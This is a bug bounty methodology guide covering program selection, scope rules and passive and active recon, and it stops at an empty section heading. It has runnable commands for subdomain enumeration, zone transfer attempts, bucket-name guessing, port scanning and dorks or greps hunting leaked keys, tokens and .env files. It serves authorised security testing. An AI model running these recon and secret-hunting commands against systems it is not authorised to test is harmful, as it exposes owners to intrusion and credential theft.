# Bug bounty methodology

The whole method in one file: pick a target, map it, hunt every class of bug on it, prove the impact, write it up. The parts run in the order you work.

Every topic uses the same five fields, so you can jump to any of them mid-hunt:

- **What this is** - one line, so you know you're in the right place.
- **Try this** - the moves, in order. Copy them.
- **Hit looks like** - what a real finding looks like here.
- **Prove it** - what to save so someone else can reproduce it.
- **Severity** - the usual band, and what moves it.

Read it once, then open the part you're working in.

## Contents

- [Rules of use](#rules-of-use)
- [Conventions](#conventions)
- [Part 1: Start here](#part-1-start-here)
  - [1.1 Reading a program page](#11-reading-a-program-page)
  - [1.2 Notes and tracking](#12-notes-and-tracking)
  - [1.3 Lab and tooling](#13-lab-and-tooling)
  - [1.4 The hunt loop](#14-the-hunt-loop)
  - [1.5 Learning loop](#15-learning-loop)
- [Part 2: Picking a target](#part-2-picking-a-target)
  - [2.1 Program types](#21-program-types)
  - [2.2 Signals that matter](#22-signals-that-matter)
  - [2.3 Scope decisions](#23-scope-decisions)
  - [2.4 Choosing your first target](#24-choosing-your-first-target)
  - [2.5 When to drop a target](#25-when-to-drop-a-target)
- [Part 3: Recon, passive](#part-3-recon-passive)
  - [3.1 Map the company](#31-map-the-company)
  - [3.2 DNS and certificates](#32-dns-and-certificates)
  - [3.3 Subdomains, passive](#33-subdomains-passive)
  - [3.4 ASN and IP space](#34-asn-and-ip-space)
  - [3.5 Search engine and code dorking](#35-search-engine-and-code-dorking)
  - [3.6 Archive and old URLs](#36-archive-and-old-urls)
  - [3.7 Fingerprinting](#37-fingerprinting)
  - [3.8 Leaks and secrets](#38-leaks-and-secrets)
- [Part 4: Recon, active](#part-4-recon-active)
  - [4.1 Subdomain brute force and permutation](#41-subdomain-brute-force-and-permutation)
  - [4.2 HTTP probing and screenshots](#42-http-probing-and-screenshots)
  - [4.3 Content discovery](#43-content-discovery)
  - [4.4 Port scanning, carefully](#44-port-scanning-carefully)
  - [4.5 JavaScript analysis](#45-javascript-analysis)
  - [4.6 Parameter mining](#46-parameter-mining)
  - [4.7 Crawling and URL collection](#47-crawling-and-url-collection)
  - [4.8 Attack surface inventory](#48-attack-surface-inventory)
- [Part 5: Hunting web](#part-5-hunting-web)
  - [5.1 The first 20 minutes on a new app](#51-the-first-20-minutes-on-a-new-app)
  - [5.2 Authentication flows](#52-authentication-flows)
  - [5.3 Sessions and tokens](#53-sessions-and-tokens)
  - [5.4 Access control (IDOR, BOLA, privilege escalation)](#54-access-control-idor-bola-privilege-escalation)
  - [5.5 XSS](#55-xss)
  - [5.6 SQL injection](#56-sql-injection)
  - [5.7 SSRF](#57-ssrf)
  - [5.8 Command injection and SSTI](#58-command-injection-and-ssti)
  - [5.9 File upload and path traversal](#59-file-upload-and-path-traversal)
  - [5.10 XXE and unsafe deserialisation](#510-xxe-and-unsafe-deserialisation)
  - [5.11 Business logic](#511-business-logic)
  - [5.12 Race conditions](#512-race-conditions)
  - [5.13 Cache poisoning and host header](#513-cache-poisoning-and-host-header)
  - [5.14 Request smuggling](#514-request-smuggling)
  - [5.15 CORS and postMessage](#515-cors-and-postmessage)
  - [5.16 CSRF and clickjacking](#516-csrf-and-clickjacking)
  - [5.17 Open redirect and information disclosure](#517-open-redirect-and-information-disclosure)
- [Part 6: Hunting APIs](#part-6-hunting-apis)
  - [6.1 API recon](#61-api-recon)
  - [6.2 BOLA and BFLA](#62-bola-and-bfla)
  - [6.3 Mass assignment](#63-mass-assignment)
  - [6.4 GraphQL](#64-graphql)
  - [6.5 Rate limits, OTP and brute force](#65-rate-limits-otp-and-brute-force)
  - [6.6 Keys and tokens](#66-keys-and-tokens)
- [Part 7: Impact and judgement](#part-7-impact-and-judgement)
  - [7.1 Proving impact](#71-proving-impact)
  - [7.2 Chaining bugs](#72-chaining-bugs)
  - [7.3 Safe testing limits](#73-safe-testing-limits)
  - [7.4 False positives](#74-false-positives)
  - [7.5 Not a bug](#75-not-a-bug)
- [Part 8: Reporting](#part-8-reporting)
  - [8.1 Report anatomy](#81-report-anatomy)
  - [8.2 Titles and summaries](#82-titles-and-summaries)
  - [8.3 Evidence and PoCs](#83-evidence-and-pocs)
  - [8.4 Impact and severity](#84-impact-and-severity)
  - [8.5 The triage conversation](#85-the-triage-conversation)
  - [8.6 After the report](#86-after-the-report)
- [Part 9: Workflow](#part-9-workflow)
  - [9.1 Time and energy](#91-time-and-energy)
  - [9.2 Tracking and metrics](#92-tracking-and-metrics)
  - [9.3 What to learn next](#93-what-to-learn-next)
  - [9.4 Working with other hunters](#94-working-with-other-hunters)
- [Part 10: Checklists](#part-10-checklists)
  - [10.1 New target checklist](#101-new-target-checklist)
  - [10.2 Per-endpoint checklist](#102-per-endpoint-checklist)
  - [10.3 Quick wins](#103-quick-wins)
  - [10.4 Payload cheatsheet](#104-payload-cheatsheet)
  - [10.5 Tool commands](#105-tool-commands)
- [Part 11: Templates](#part-11-templates)
  - [11.1 Report template](#111-report-template)
  - [11.2 Target note template](#112-target-note-template)
  - [11.3 Recon sheet](#113-recon-sheet)

## Rules of use

**Scope.** The program page is the only source of truth: not the company's main site, not "it's obviously theirs", not a host that resolves to their IP. Wildcards still exclude other companies' hosted stuff, so read the exclusions every time. Third-party services on their page (Zendesk, Statuspage, Salesforce, Shopify) are usually out of scope and owned by someone else. Not sure? Ask in the program's own channel before testing. Acquired brands and old domains are out until the scope line names them.

**Data.** Two accounts you created, one attacker and one victim. If you can reach another user's data: open one record, screenshot it blurred, stop. No downloading, no counting, no enumerating. If you hit real customer data by accident: stop, write down what you saw (no copies), report it immediately, and say you stopped. Never write to, delete from, or reconfigure someone else's account.

**Damage.** No destructive payloads, no `DROP TABLE`, no `rm -rf`, no mass email. Rate limit everything and halve the thread count of any tool that has one. No load tests or brute force on production unless the program allows it and gives limits. One slow request is proof of DoS; ten thousand is an incident.

**Disclosure.** Nothing public until the program says it's fixed and allows it. Their policy beats your excitement. Don't name the target in notes you share. No disclosure policy means it's not allowed.

**Honesty.** Report what you did, in order, including any rule you broke: programs forgive a disclosed mistake and never forgive a hidden one. Don't inflate impact, and don't report one bug three times under different names.

## Conventions

- Test IDs and names follow OWASP WSTG v4.2 (INPV-05 is SQL injection, ATHZ-04 is IDOR), so notes and reports line up with the guide.
- Payloads here are probes, not exploits: the smallest thing that proves the condition.
- Severity bands assume a normal SaaS web app. Adjust for the program's data, money flows and its own table.
- Nothing here names a program, a target or a finding.
- Structure and test IDs come from WSTG v4.2 (CC BY-SA 4.0). All text is original. Sources and licence: [ATTRIBUTION.md](ATTRIBUTION.md).

## Part 1: Start here

The run-up. Read this before you touch a target.

### 1.1 Reading a program page

**What this is** Getting everything the program will tell you before you spend an hour.

**Try this**

1. **Copy the scope exactly** into your note: every asset, wildcard and exclusion, as text.
2. **Check the asset types.** Web, API, mobile, hardware, source. Mobile only means don't spend a week on their web app.
3. **Read the reward table.** If XSS pays $100 and IDOR pays $3,000, that's what triage accepts.
4. **Read response and resolution times.** Two weeks means duplicate risk and your report sits.
5. **Read the statistics:** resolved, average bounty, paid rate, duplicate rate, informative rate.
6. **Read the out-of-scope bug list.** Headers, self-XSS, CSV injection, rate limiting. This is how you avoid a month of N/As.
7. **Read the rules of engagement:** required headers, test accounts, scanning allowed, production off limits.
8. **Read disclosure policy and safe harbour.** Neither means test more conservatively and never write about it.

**Hit looks like** A program you can describe in five lines: scope, what pays, how fast they answer, what they refuse, whether you can talk later.

**Prove it** Screenshot of the scope table with the date, and the exact policy text in the note.

**Severity** Not a finding, but getting it wrong turns a critical bug into a legal problem.

### 1.2 Notes and tracking

**What this is** One note per program, one sheet for all of them. No lost leads, no repeated tests.

**Try this**

1. **One markdown note per program:**

```
# <program>
## Scope (copied exact, dated)
## Out of scope
## Accounts I created (label only, no passwords)
## Hosts found
## Interesting endpoints
## Things I tried that failed (with the request)
## Dead ends
## Open leads
## Findings
```

2. **One inventory sheet across targets:** asset, type, tech, auth needed, interesting feature, priority, status, last looked.
3. **Write the failures down** with the request. They stop you repeating the same test in three weeks.
4. **Paste raw requests**, not descriptions, so you can replay them.
5. **Timestamp everything.** Programs change.
6. **No passwords in the note.** Label accounts `victim-a` and `attacker-b`; credentials live in the password manager.
7. **One idea per line under Open leads**, worked in order.
8. **Add a block when you find something:** the bug, the proving request, the impact sentence, the report ID.

**Hit looks like** You sit down, open the note, and the next move is already written.

**Prove it** Screenshots of anything hard to reproduce later, named with the date.

### 1.3 Lab and tooling

**What this is** A setup you can rebuild in an hour. Tools are cheap; knowing which to run is the skill.

**Try this**

1. **Proxy:** Burp, one project per target, scope limited to in-scope hosts, intercept off, history on.
2. **Browsers:** Firefox with FoxyProxy plus a clean second profile. Attacker and victim sessions never mix.
3. **A VPS** for out-of-band and long scans, so noisy traffic stays off your home IP.
4. **Out-of-band:** Burp Collaborator, interactsh, or a domain with a catch-all. Needed for blind SSRF, XSS and XXE.
5. **Subdomains:** `subfinder`, `amass -passive`, `assetfinder`. **Resolution:** `dnsx`, `puredns`.
6. **Probing:** `httpx`. **URLs:** `katana`, `gau`, `waybackurls`. **Content:** `ffuf`, `feroxbuster`.
7. **`nuclei` with templates you read first**, `arjun` for params, `gf` to sort URLs by class.
8. **Write your own wordlist after the first hour** from their product names and docs. Custom beats generic.

**Hit looks like** A tool says "possible SQLi" and you go look. Output is a lead, never a finding.

**Prove it** If a tool's output lands in a report, the command and version go with it.

### 1.4 The hunt loop

**What this is** A repeatable 2-3 hour session, same order every time.

**Try this**

1. **Pick up where you left off (5 min).** Open the note, read Open leads, work the top one.
2. **Warm-up pass (20 min).** Use the app like a user: register, log in, click every feature. Note every input, every displayed field, every state change. Most bugs come from here.
3. **One focused hunt (60-90 min).** One feature, one bug class, no tab-hopping.
4. **Follow the money (30 min).** Access control and business logic. Nobody's scanner covers them.
5. **One recon trick (15 min).** One new host, JS file or parameter source.
6. **Write it down (10 min).** What you tested, what you found, what's next.

**Hit looks like** One target per session, stop at the timer and not at "one more idea", chase a weird response the moment it shows.

**Prove it** Three lines in the note at the end. That's the handoff to future you.

### 1.5 Learning loop

**What this is** Getting better on purpose, one hour a week.

**Try this**

1. **Read two disclosed reports** in a class you're weak on, not the big-bounty ones.
2. **Reconstruct the path, not the payload:** how did they notice it, what did they look at first, what felt wrong.
3. **Read the triager's comments.** "Can you show impact on another user?" is the most common question in the world.
4. **Notice what they left out.** If the report starts at an endpoint, how did they find it?
5. **Write three lines in `lessons.md`:** the class, the tell, the check to add.
6. **Update one section of this file** when a lesson changes how you work.
7. **Do the labs.** PortSwigger for anything unreliable, then rebuild one disclosed finding yourself.
8. **Retest your old findings** when a program fixes something. The fix tells you what the dev thought the bug was.

**Hit looks like** Reading without hunting is entertainment; hunting without reading is slow. Small doses of both, weekly.

## Part 2: Picking a target

The target choice decides more about the outcome than any technique. A good hunter on a dead program makes zero.

### 2.1 Program types

**What this is** Knowing what you're signing up for.

**Try this**

1. **Public bounty:** anyone joins, competition is heavy. Good for learning, bad for being first.
2. **Private bounty:** invite only, smaller crowd, faster triage. Most of the money is here, and the invite comes from clean reports on public programs.
3. **VDP:** no money, fast triage, real feedback. Practice plus reputation.
4. **Platform over direct** for the first year: a platform handles triage and payment. Direct pays more, answers slower, pays when it feels like it.
5. **Time-boxed events** last: bad signal-to-noise for a beginner.

**Hit looks like** You know who reads your report before writing it. In-house security answers with detail; a support inbox answers in a month with "working as intended".

**Prove it** Check their disclosed reports and resolved count first. A history of paid reports is a program that pays.

### 2.2 Signals that matter

**What this is** Judging a program in ten minutes with numbers, not vibes.

**Try this**

1. **Reports resolved vs received.** 3,000 received and 2,900 resolved is alive; 400 resolved is a graveyard.
2. **Median first response.** Under 3 days is workable. Over 14 and your finding sits unread while the app changes.
3. **Median time to bounty.** Fast response with slow payment is still slow.
4. **% of reports that pay.** Low payout plus high volume tells you what they call a bug.
5. **Duplicate rate.** High means the surface is farmed. Aim at features nobody bothers with.
6. **Average bounty, not the maximum.** The top row is a lottery ticket.
7. **Changelog and docs.** Shipping weekly means new surface; good docs mean you understand the product in an hour.

**Hit looks like** A program that answers in days, pays a real average, and documents its product.

**Prove it** Screenshot the stats page with the date. Programs change their numbers.

### 2.3 Scope decisions

**What this is** Getting the in/out question right before testing, not after.

**Try this**

1. **Read the line exactly.** `example.com` is that host only, not `www` or `api`. `*.example.com` is subdomains, usually not the bare domain. `/v2` in the path means `/v1` may be out.
2. **Treat as out until proven otherwise:** a subdomain pointing at Zendesk, Shopify, Statuspage or Salesforce; a vendor bucket with their name; an acquired brand; a wildcard on a shared host.
3. **Read the exclusions twice.** Third-party services, marketing sites, status pages, acquisitions.
4. **Ask before testing,** one message: "Is `x.example.com` in scope? It's not in the list and it looks like part of the same product. Happy to wait."
5. **Ask before, not after.** After looks like an excuse.

**Hit looks like** A great bug outside scope: worth zero, sometimes a legal letter. Asking costs a day; guessing costs the account.

**Prove it** The exact scope text, the date, and a screenshot.

### 2.4 Choosing your first target

**What this is** Picking something you can finish, so month one produces a finding.

**Try this**

1. **One product, not a company.** A single web app with a login.
2. **A surface you can hold in your head.** Under 20 hosts.
3. **Something you'd use as a real user.** Understanding the workflow is half the hunting.
4. **A program that answers fast**, whose exclusions don't kill every class you know.
5. **Not the most popular program.** Pick one with 30 reports, not 3,000.
6. **Then:** full passive recon, one active pass, the inventory sheet, and hunt the top three items.

**Hit looks like** You mapped everything, tested the top features, wrote down the dead ends. That's a win with no payout.

**Prove it** The inventory sheet, ranked: feature with data behind it first, login page last.

### 2.5 When to drop a target

**What this is** Stopping on a program that won't pay without calling it giving up.

**Try this**

1. **Drop it** after three sessions with zero leads on a mapped surface, when triage answers in weeks with one line, when everything comes back Informative "by design", when duplicates land on everything, when scope shrank to nothing, or when the app stopped shipping.
2. **Don't drop it** over one N/A, boredom on one feature, or someone else finding it first. Switch features, not programs.
3. **Park it properly:** one paragraph on what's mapped, tested, left and why you stopped, plus a reminder in a few months.

**Hit looks like** Time is the only real budget. An hour on a dead program is an hour off one that pays.

## Part 3: Recon, passive

Everything you can learn without sending a packet to the target. Do this fully before the active part: the map decides where the hunt goes.

### 3.1 Map the company

**What this is** Knowing what the company is before hunting it. Half the good findings come from a host nobody remembered.

**Try this**

1. **List the features that hold data:** teams, billing, exports, integrations, sharing, API keys. Marketing site, docs, pricing, changelog.
2. **List the brands:** old names, regional names, product names. Each is a domain and often a forgotten app.
3. **Find the acquisitions** in their newsroom, then their old domains and apps. Migrations leave old SSO, old APIs, old buckets.
4. **Read the status, trust and careers pages** for vendor names, internal services and the stack.
5. **Read the developer docs** for API versions, auth model, webhooks. That's the spec for what you attack.
6. **Read the help centre** for flows you'd never find by clicking: bulk import, SSO setup, data export.

**Hit looks like** A list of surfaces, not a company profile: apps, API versions, integrations, exports, admin tools. Acquisitions and old brands are where neglected apps live, and neglected apps are where the bugs are.

**Prove it** Ten plain lines in the note: product, URL, what it does, needs an account, how it authenticates.

### 3.2 DNS and certificates

**What this is** The biggest hostname list for free. Certificate transparency is the best single source.

**Try this**

1. **Certificate transparency**, then the org view (`?O=Example+Inc`) for their other domains:

```bash
curl -s "https://crt.sh/?q=%25.example.com&output=json" \
  | jq -r '.[].name_value' | sed 's/\*\.//g' | sort -u > crtsh.txt
```

2. **All DNS records.** TXT is the interesting one: SPF names mail providers, `_dmarc` shows policy, verification records name SaaS vendors.

```bash
dig +short example.com ANY
dig +short _dmarc.example.com TXT
dig +short example.com TXT | grep -i 'spf\|verify'
```

3. **Try a zone transfer.** Nearly always refused, one command:

```bash
for ns in $(dig +short NS example.com); do dig axfr example.com @$ns; done
```

4. **Passive DNS:** SecurityTrails, VirusTotal, DNSDumpster, ViewDNS. Each free tier sees different history.
5. **Follow CNAME chains.** A CNAME to a third party is a takeover candidate:

```bash
dnsx -l hosts.txt -cname -resp -silent
```

**Hit looks like** Wildcards lie: if `*.example.com` resolves to one IP, every random subdomain "exists". Old certificates name hosts retired in 2019 that sometimes still answer.

**Prove it** `hosts.txt`, `cnames.txt`, and the vendor list from TXT records.

### 3.3 Subdomains, passive

**What this is** Hostnames without touching the target. Quiet and usually enough.

**Try this**

1. **Run several sources and merge.** No single tool has the whole picture:

```bash
subfinder -d example.com -all -silent > subs1.txt
amass enum -passive -d example.com -o subs2.txt
assetfinder --subs-only example.com > subs3.txt
cat subs1.txt subs2.txt subs3.txt crtsh.txt | sort -u > subs-all.txt
```

2. **Add what the tools miss:** `chaos -d example.com`, urlscan.io `domain:example.com`, Shodan `hostname:example.com`, Censys certificates, VirusTotal `/domains`, their GitHub repos.
3. **Resolve everything:**

```bash
dnsx -l subs-all.txt -a -resp -silent -o resolved.txt
```

4. **Resolve with `-cname` too.** A dead subdomain with a dangling CNAME is a takeover candidate.
5. **Eyeball the names:** `dev-`, `staging-`, `admin-`, `jenkins`, `gitlab`, `vpn`, `old-`, `beta-`, `api-v1`. Those go first.
6. **Feed every new host back** through resolution and probing.

**Hit looks like** Volume isn't coverage: 400 hosts on one CDN page are noise, 40 different apps are a hunt. Naming patterns are the find (`api-<region>` means the other regions exist), and old environments are weaker.

**Prove it** `subs-all.txt`, `resolved.txt`, and a shortlist of ten hosts that look like separate apps.

### 3.4 ASN and IP space

**What this is** Hosts with no DNS name, and where the infrastructure really lives.

**Try this**

1. **Find the ASN** on `bgp.he.net` or from a mail server:

```bash
whois -h whois.cymru.com " -v 203.0.113.10"
```

2. **Get the prefixes:** `bgp.he.net/AS12345#_prefixes`, or `whois -h whois.radb.net -- '-i origin AS12345'`.
3. **Reverse DNS on the ranges.** PTR records name internal services:

```bash
for ip in $(prips 203.0.113.0/24); do dig +short -x $ip; done
```

4. **Shodan and Censys by netblock** (`net:203.0.113.0/24`) for ports, banners and certs, without sending a packet.
5. **Pivot on TLS and favicon:** `ssl:"example.com"` finds hosts whose cert names the domain even when DNS doesn't.
6. **If the ranges are AWS, Azure or GCP, stop** and use cert and org searches instead.

**Hit looks like** A self-hosted range holding VPN, mail and old portals. Most targets are cloud, so this is a 20-minute step.

**Prove it** `ips.txt`, `netblocks.txt` marked self-hosted or cloud, dated Shodan searches. Never scan a whole netblock: other companies live in shared ranges.

### 3.5 Search engine and code dorking

**What this is** What the company published by accident. Highest-value passive step after subdomains.

**Try this**

1. **Google and Bing:**

```
site:example.com -www
site:example.com ext:env OR ext:sql OR ext:log OR ext:bak
site:example.com inurl:admin OR inurl:debug OR inurl:staging
site:example.com intitle:"index of"
site:example.com "api_key" OR "apikey" OR "secret"
```

2. **GitHub code search**, org first then the domain string:

```
org:example-org filename:.env
org:example-org "password" OR "secret" OR "token"
"example.com" "Authorization: Bearer"
```

3. **Read their public repos** for internal hostnames, staging URLs, test credentials, CI configs, Terraform with bucket names. Check gists and wikis too.
4. **Grep.app and Sourcegraph** for the domain string in public code, including forks.
5. **Search a unique error string** from their app. It finds other deployments and forum posts with stack traces.
6. **Check Google's cache** for deleted admin pages.

**Hit looks like** A leaked key is a finding only if it's live and in scope: test with one read (`whoami`), never a write, then report and stop using it. A leaked hostname is a lead. Check the commit date.

**Prove it** The result or commit URL with the date, and for a live key the request, the response proving access, and the scope.

### 3.6 Archive and old URLs

**What this is** Endpoints that still work but nobody remembers.

**Try this**

1. **Wayback for the whole domain:**

```bash
curl -s "http://web.archive.org/cdx/search/cdx?url=*.example.com&output=text&fl=original&collapse=urlkey" \
  | sort -u > wayback.txt
```

2. **Add the URL tools:**

```bash
gau --threads 5 example.com > gau.txt
waybackurls example.com > wb.txt
cat gau.txt wb.txt wayback.txt | sort -u > urls-all.txt
```

3. **Filter for the interesting shapes:**

```bash
grep -E '\?|=' urls-all.txt | sort -u > urls-params.txt
grep -Ei '\.(js|json|xml|env|bak|old|zip|sql|log)$' urls-all.txt
grep -Ei 'api|v1|v2|internal|admin|debug|test' urls-all.txt
```

4. **Read old JavaScript.** A 2020 bundle may call endpoints still live and long gone from the UI.
5. **Try the retired API versions.** `/api/v1` from an old mobile app often still answers, with weaker auth.
6. **Diff an old page against the current one.** Removed features often keep live endpoints.

**Hit looks like** Old endpoints with old auth: `/api/v1/user?id=` from 2019 may predate the check `/api/v2` has. Deprecated is not dead.

**Prove it** `urls-params.txt`, kept for the whole engagement. It feeds parameter mining and `gf`.

### 3.7 Fingerprinting

**What this is** What runs on each host, because the stack decides which bug classes are worth your time.

**Try this**

1. **Probe everything:**

```bash
httpx -l resolved.txt -title -tech-detect -status-code -web-server -cdn -silent -o probed.txt
```

2. **Read the headers:** `Server`, `X-Powered-By`, `Via`, `CF-Ray`, `X-Vercel-Id`, `X-Amz-Cf-Id`.
3. **Favicon hash**, then Shodan `http.favicon.hash:<hash>`:

```bash
python3 -c "
import mmh3, requests, codecs
r = requests.get('https://example.com/favicon.ico')
print(mmh3.hash(codecs.encode(r.content, 'base64')))"
```

4. **TLS fields:** issuer, SAN list, org. Censys and Shodan search `parsed.names:example.com`.
5. **Default files:** `/robots.txt`, `/sitemap.xml`, `/.well-known/security.txt`, `/404`. Framework error pages name the framework.
6. **Product paths:** `/actuator`, `/wp-login.php`, `/graphql`, `/api/swagger.json`, `/_next/`, `/server-status`.
7. **Test for a WAF** with one bad request (`/?x=<script>`) and read the response shape.

**Hit looks like** Tech detection is a hint: a reverse proxy hides the real stack. A WAF changes how you test, not whether you test. The same app on another host is a different target.

**Prove it** One line per host: URL, status, title, tech, WAF, screenshot, and a tag (`login`, `api`, `admin`, `docs`, `static`).

### 3.8 Leaks and secrets

**What this is** Data exposed by mistake. Fastest path to a high-severity finding and the easiest to get wrong.

**Try this**

1. **Guess bucket names and check them:**

```bash
for name in example example-com example-assets example-backups example-dev; do
  for suffix in "" "-prod" "-dev" "-backup" "-static" "-media"; do
    curl -s -o /dev/null -w "%{http_code} $name$suffix\n" "https://$name$suffix.s3.amazonaws.com/"
  done
done
```

   `200` with `ListBucketResult` is a public listing, `403` exists but closed, `NoSuchBucket` is a takeover question.
2. **Check pastes and forums:** Pastebin, GitHub gists, Stack Overflow configs.
3. **Check public documents:** PDFs with metadata, public Notion pages, Trello boards, Google Docs.
4. **Check job posts and support tickets** for internal dashboards, keys in attachments, hostnames in stack traces.
5. **Check packages:** Docker Hub images, npm packages with config baked in, Postman collections.
6. **Check open services** on hosts tied to the target: Elasticsearch, Kibana, Jenkins, Grafana, MinIO.

**Hit looks like** A public listing, a live key, an open dashboard. Verify with the smallest possible read: one object, one index, one document, then stop. Downloading a bucket turns a finding into an incident.

**Prove it** URL, timestamp, HTTP status, screenshot with values blurred, one line on the data. Tie ownership through the cert, CNAME, their JS or the contents.

## Part 4: Recon, active

Now you touch the target. Normal web traffic, but visible to them, so it's slow and polite.

### 4.1 Subdomain brute force and permutation

**What this is** Finding the hosts passive sources missed: dev, staging, regional, internal tools.

**Try this**

1. **Check for a wildcard first.** If `randomstring123.example.com` resolves, every result is a lie: `dig +short randomstring123.example.com`.
2. **Brute force once with a good list:**

```bash
puredns bruteforce wordlist.txt example.com -r resolvers.txt -w found.txt
```

3. **Permute the hosts you have.** This beats any wordlist because it uses their naming:

```bash
cat resolved-hosts.txt | alterx -silent | dnsx -silent -a -resp
```

   `api.example.com` becomes `api-dev`, `api-staging`, `api2`, `api-internal`, `api-admin`.
4. **Resolve with CNAMEs kept**, then drop the noise: one IP and one title across 200 hosts is not 200 apps.

```bash
dnsx -l all-candidates.txt -a -cname -resp -silent -o resolved.txt
```

**Hit looks like** Staging and dev, built for convenience: no WAF, debug on, test data, weak auth. Twenty variants written by hand beat a wordlist.

**Prove it** New hosts in the master list with the source noted (passive, brute, permutation).

### 4.2 HTTP probing and screenshots

**What this is** Turning hostnames into a map you can look at.

**Try this**

1. **Probe both schemes and the usual ports:**

```bash
httpx -l resolved.txt -ports 80,443,8080,8443,8000,3000 -title -tech-detect \
  -status-code -content-length -web-server -location -silent -o probed.txt
```

2. **Screenshot everything that answers:**

```bash
cat probed.txt | awk '{print $1}' > live-urls.txt
gowitness scan file -f live-urls.txt --screenshot-path ./shots
```

3. **Sort by what it looks like:** login, admin panel, default page, docs, API JSON, error page, parked domain.
4. **Read titles in bulk.** Duplicates are one app; outliers are interesting.
5. **Note redirects.** To `/login` means an app; to another domain means a third party or a takeover.
6. **Flag basic auth** (401 with `WWW-Authenticate`) and catch-alls (200 with the same 300 bytes everywhere).

**Hit looks like** The screenshot is the fastest filter. Content length clusters are one default page; the host at 84,000 bytes is an app. A 403 is a target, not a dead end.

**Prove it** `probed.txt`, the screenshots, and one inventory row per live app with a tag and a priority.

### 4.3 Content discovery

**What this is** Paths the app doesn't link: admin panels, backups, old API versions, debug endpoints, configs.

**Try this**

1. **Read what it gives free:** `/robots.txt`, `/sitemap.xml`, `/crossdomain.xml`, `/.well-known/security.txt`.
2. **Fuzz directories**, filtering the catch-all size (`-fs`, taken from a random path first):

```bash
ffuf -u https://example.com/FUZZ -w wordlist.txt -mc 200,204,301,302,401,403 -fs 1234 -t 40
```

3. **Try the extensions that matter:** `.bak`, `.old`, `.zip`, `.sql`, `.env`, `.git/HEAD`, `.svn/entries`, `swagger.json`, `openapi.json`.
4. **Fuzz vhosts.** A `Host` header for an internal name can land on a different app:

```bash
ffuf -u https://203.0.113.10 -H "Host: FUZZ.example.com" -w vhosts.txt -fs 4242
```

5. **Look for the docs:** `/api/docs`, `/swagger`, `/redoc`, `/graphiql`, `/actuator`, `/health`, `/metrics`.
6. **Recurse one level** into listings and interesting 403s, no deeper.

**Hit looks like** `backup.zip` or `db.sql` in the webroot is critical: check minimally, report immediately. A 403 on `/admin` is a lead: test whether the check is real (`/admin/`, `/admin//`, case, headers).

**Prove it** A list of paths with status and size, tagged, added to the note as leads.

### 4.4 Port scanning, carefully

**What this is** Services the web app hides. The easiest way to cause an incident, so slowly.

**Try this**

1. **Only scan IPs already tied to the target** by DNS, cert or banner. Never a provider netblock.
2. **Top ports first, then the full range on one host:**

```bash
naabu -host app.example.com -top-ports 1000 -rate 200 -silent
nmap -sV -Pn -p- --min-rate 300 --max-retries 1 app.example.com
```

3. **Read banners, don't attack them.** An open 6379 with `redis_version` tells the story; you don't need to write a key.
4. **Check the usual exposed services:** Elasticsearch 9200, Kibana 5601, Jenkins 8080, Grafana 3000, Redis 6379, Mongo 27017, MinIO 9000, Docker 2375, Solr 8983.
5. **Check TLS on odd ports.** HTTPS on 8443 with a valid cert for the domain is their estate.
6. **Record what answered and stop.** No brute force on SSH or RDP.

**Hit looks like** An open port is context, not a vulnerability. `3306` is a finding only if it accepts a connection and leaks something.

**Prove it** Port, service, banner, screenshot of the response, never of data behind it. Check the rules first: some programs forbid scanning.

### 4.5 JavaScript analysis

**What this is** The frontend knows every endpoint, parameter and sometimes every secret.

**Try this**

1. **Collect the JS files:**

```bash
katana -u https://app.example.com -jc -d 3 -silent | grep '\.js$' | sort -u > js-files.txt
```

2. **Extract paths and hosts** (`LinkFinder`, `jsluice`, `xnLinkFinder` beat grep):

```bash
cat js-files.txt | while read u; do curl -s "$u"; done > all.js
grep -oE '"/[a-zA-Z0-9_./-]{2,}"' all.js | sort -u > paths.txt
grep -oE 'https?://[a-zA-Z0-9._/-]+' all.js | sort -u > hosts.txt
```

3. **Grep the words that pay:** `apiKey`, `token`, `secret`, `client_id`, `redirect_uri`, `internal`, `admin`, `graphql`, `firebase`, `s3`, `bucket`.
4. **Try the source map.** `app.js.map` gives the original source with comments:

```bash
curl -s -o /dev/null -w "%{http_code}\n" https://app.example.com/static/js/main.js.map
```

5. **Read the auth logic:** where the token lives, how refresh works, which headers are added.
6. **Read old bundles** from the archive, and watch the network tab while you click.

**Hit looks like** An endpoint in JS is a lead: whether it checks auth is what you test. A hardcoded key is usually a public key (Stripe publishable, Firebase, Maps), so check before reporting.

**Prove it** `paths.txt`, `hosts.txt`, params per endpoint, and the interesting greps with context.

### 4.6 Parameter mining

**What this is** Params the UI never shows. Hidden params are where mass assignment, IDOR and debug behaviour live.

**Try this**

1. **Collect URLs with parameters:** `cat urls-all.txt | grep '=' | sort -u > with-params.txt`.
2. **Mine per endpoint**, with a wordlist built from every key in their JSON bodies:

```bash
arjun -u https://app.example.com/api/user -m GET,POST -w params.txt
```

3. **Try the boring ones by hand:** `admin`, `debug`, `test`, `internal`, `role`, `is_admin`, `verified`, `id`, `user_id`, `account_id`, `fields`, `include`, `expand`, `callback`, `redirect`, `url`, `next`.
4. **Sort URLs by bug class:**

```bash
cat with-params.txt | gf ssrf | sort -u
cat with-params.txt | gf redirect | sort -u
cat with-params.txt | gf sqli | sort -u
cat with-params.txt | gf xss | sort -u
```

5. **Compare responses.** A param that changes body, headers or timing is doing something.
6. **Add fields to JSON bodies** and watch for them coming back.
7. **Try the mobile app's params.** Same API, more fields.

**Hit looks like** One parameter at a time. A reflected param is a place to test XSS, not XSS. `is_admin=true` in a profile update is the classic mass assignment find.

**Prove it** Per endpoint: the params that changed something, the request that showed it, what changed.

### 4.7 Crawling and URL collection

**What this is** One deduped, normalised list of every URL. Everything downstream runs off it.

**Try this**

1. **Crawl logged in.** Unauthenticated crawling misses most of the app:

```bash
katana -u https://app.example.com -jc -d 4 -kf all \
  -H "Cookie: session=..." -silent -o crawled.txt
```

2. **Crawl SPAs headless** (`katana -headless`, Playwright), because many apps render routes in JS.
3. **Merge every source:**

```bash
cat crawled.txt gau.txt wayback.txt js-paths.txt | sed 's/#.*//' | sort -u > urls-final.txt
```

4. **Normalise:** strip session ids, sort query params, lowercase hosts. Otherwise one endpoint looks like 400.
5. **Group by path shape**, replacing ids with `{id}`, to see the real endpoint count.
6. **Mark the interesting ones:** `=`, `.json`, `/api/`, `upload`, `export`, `invite`, `admin`, `debug`, `redirect`.

**Hit looks like** 20,000 URLs is usually 200 endpoints. Authenticated crawling is the whole difference, and old URLs often still answer.

**Prove it** `urls-final.txt` and a grouped `endpoints.txt`.

### 4.8 Attack surface inventory

